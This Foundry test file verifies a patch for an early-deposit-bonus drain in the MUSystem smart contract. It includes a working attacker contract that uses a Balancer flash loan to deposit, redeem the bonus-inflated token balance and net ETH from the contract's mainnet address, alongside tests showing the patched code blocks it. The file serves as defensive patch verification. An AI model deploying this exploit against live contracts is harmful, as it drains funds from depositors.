// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the MUSystem (Mutual Uniting System) early-deposit-bonus drain.
//
// The fix (patch/fix.diff): deposit() books only the ETH actually paid as the caller's
// refundable deposit and first-deposit refund base (the early-deposit bonus is tokens, not
// ETH paid in), never pays bonus tokens out in ETH when the pack runs short, and records the
// bonus tokens as locked for the current pack; withdraw() cannot redeem locked bonus tokens
// until the pack moves on. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/MUSystem.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-09-MUS_exp --match-path test/MUS_patch.sol -vv

interface IWETH {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function withdraw(uint256) external;
    function deposit() external payable;
}

interface IMUSystem {
    function deposit() external payable;
    function withdraw(uint256 WithdrawAmount, uint256 WithdrawTokens, bool AllowToUseDisparity) external;
    function balanceOf(address) external view returns (uint256);
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] calldata tokens, uint256[] calldata amounts, bytes calldata userData)
        external;
}

IMUSystem constant MUS = IMUSystem(0x9bDF81e6066D32764b7E75a1b5577237e06d9364);
IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IBalancerVault constant VAULT = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

/// The attack from test/MUS_exp.sol, moved into its own contract (a fresh depositor) so it
/// can run against both versions: flash-borrow D, deposit, redeem the whole minted balance,
/// repay. Whatever ETH is left is the net drained from MUS.
contract MUSAttacker {
    uint256 constant DEPOSIT = 53_355_703_172210117028; // real cycle-1 deposit amount (wei)

    function run() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = DEPOSIT;
        VAULT.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] calldata, uint256[] calldata amounts, uint256[] calldata, bytes calldata)
        external
    {
        require(msg.sender == address(VAULT), "only vault");
        WETH.withdraw(amounts[0]);
        uint256 before = address(this).balance;
        MUS.deposit{value: DEPOSIT}();
        uint256 minted = MUS.balanceOf(address(this));
        MUS.withdraw(0, minted, true);
        require(address(this).balance > before, "cycle did not net a profit");
        WETH.deposit{value: DEPOSIT}();
        WETH.transfer(address(VAULT), amounts[0]);
    }

    receive() external payable {}
}

contract MUSPatchTest is Test {
    uint256 constant FORK_BLOCK = 26087602; // offline anvil_state = pre-tx-138 prestate (pack funded)
    string constant PATCHED_RUNTIME = "patch/runtime/0x9bdf81e6066d32764b7e75a1b5577237e06d9364.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", FORK_BLOCK);
        vm.label(address(MUS), "MUSystem");
    }

    function _applyPatch() internal {
        vm.etch(address(MUS), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// aboutCurrentPack() returns 13 static words: [0] pack number, [4] tokens left in the pack,
    /// [7] sellout price, [8] buyout price (wei per 1e-14 MUS).
    function _price() internal view returns (uint256 sellout, uint256 buyout, uint256 available, uint256 packNum) {
        (bool ok, bytes memory r) = address(MUS).staticcall(abi.encodeWithSignature("aboutCurrentPack()"));
        require(ok, "aboutCurrentPack");
        packNum = _word(r, 0);
        available = _word(r, 4);
        sellout = _word(r, 7);
        buyout = _word(r, 8);
    }

    function _word(bytes memory r, uint256 i) internal pure returns (uint256 v) {
        assembly {
            v := mload(add(r, add(32, mul(i, 32))))
        }
    }

    /// Control: on the original code one fresh deposit-withdraw cycle nets ~0.4002 ETH out of MUS.
    function test_vulnerable_cycleDrainsPool() public {
        uint256 musBefore = address(MUS).balance;
        MUSAttacker attacker = new MUSAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker net ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: MUS lost", musBefore - address(MUS).balance, 18);
        assertEq(address(attacker).balance, 400167773791578324, "net over-extraction (to the wei)");
        assertEq(musBefore - address(MUS).balance, 400167773791578324, "MUS pays the surplus");
    }

    /// The same attack against the patched code: withdraw() refuses the locked bonus tokens,
    /// the whole flash-loaned cycle reverts, MUS keeps its ETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 musBefore = address(MUS).balance;
        MUSAttacker attacker = new MUSAttacker();
        vm.expectRevert(bytes("MUS: bonus tokens locked until next pack"));
        attacker.run();
        emit log_named_decimal_uint("patched: MUS balance before", musBefore, 18);
        emit log_named_decimal_uint("patched: MUS balance after", address(MUS).balance, 18);
        assertEq(address(MUS).balance, musBefore, "MUS keeps its ETH");
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
        assertEq(MUS.balanceOf(address(attacker)), 0, "no MUS left with the attacker");
    }

    /// Even redeeming only the unlocked (paid-for) tokens, a same-pack exit returns at most the
    /// ETH paid in; the bonus tokens stay with the depositor.
    function test_patched_samePackExitReturnsOnlyWhatWasPaid() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 paid = 10 ether;
        vm.deal(alice, paid);
        (uint256 sellout,,,) = _price();
        uint256 paidTokens = (paid + sellout - 1) / sellout; // deposit() rounds the tokens up

        vm.prank(alice);
        MUS.deposit{value: paid}();
        uint256 tokens = MUS.balanceOf(alice);
        uint256 bonusTokens = tokens - paidTokens;
        assertGt(bonusTokens, 0, "early-deposit bonus still granted");
        emit log_named_decimal_uint("alice: refund paid inside deposit()", alice.balance, 18);
        assertEq(alice.balance, paid * 6 / 10, "first refund is 60% of the ETH paid, bonus excluded");

        vm.prank(alice);
        vm.expectRevert(bytes("MUS: bonus tokens locked until next pack"));
        MUS.withdraw(0, tokens, true);

        vm.prank(alice);
        MUS.withdraw(0, paidTokens, true);
        emit log_named_decimal_uint("alice: ETH back after same-pack exit", alice.balance, 18);
        emit log_named_uint("alice: bonus tokens kept", MUS.balanceOf(alice));
        assertLe(alice.balance, paid + sellout, "no more than paid (+ at most one token of rounding)");
        assertGe(alice.balance, paid - sellout, "honest exit gets its deposit back");
        assertEq(MUS.balanceOf(alice), bonusTokens, "bonus tokens remain");
    }

    /// The lock is per pack: once CurrentPackNumber moves on, the bonus tokens are ordinary
    /// tokens again and the whole balance can be redeemed at the pack's buyout price.
    /// (A real pack sell-out cannot be replayed here: the offline state is a prestateTracer
    /// snapshot that holds only the 287 slots the attack tx read, and the pack transition
    /// reads slots it does not contain, e.g. NextPackTokenPriceBuyout. So the test moves the
    /// pack counter directly; prices and balances are the live ones.)
    function test_patched_bonusUnlocksInNextPack() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 10 ether);
        vm.prank(alice);
        MUS.deposit{value: 10 ether}();
        uint256 tokens = MUS.balanceOf(alice);

        vm.prank(alice);
        vm.expectRevert(bytes("MUS: bonus tokens locked until next pack"));
        MUS.withdraw(0, tokens, true);

        (, uint256 buyout,, uint256 packNum) = _price();
        assertEq(uint256(vm.load(address(MUS), bytes32(uint256(18)))), packNum, "slot 18 = CurrentPackNumber");
        vm.store(address(MUS), bytes32(uint256(18)), bytes32(packNum + 1));

        uint256 aliceBefore = alice.balance;
        vm.prank(alice);
        MUS.withdraw(0, tokens, true); // whole balance, bonus included
        emit log_named_decimal_uint("alice: ETH for all tokens in the next pack", alice.balance - aliceBefore, 18);
        assertEq(MUS.balanceOf(alice), 0, "bonus tokens redeemable once the pack moved on");
        assertGt(alice.balance, aliceBefore, "redeemed for ETH");
        assertLe(alice.balance - aliceBefore, tokens * buyout, "at most the buyout value of the tokens");
    }
}
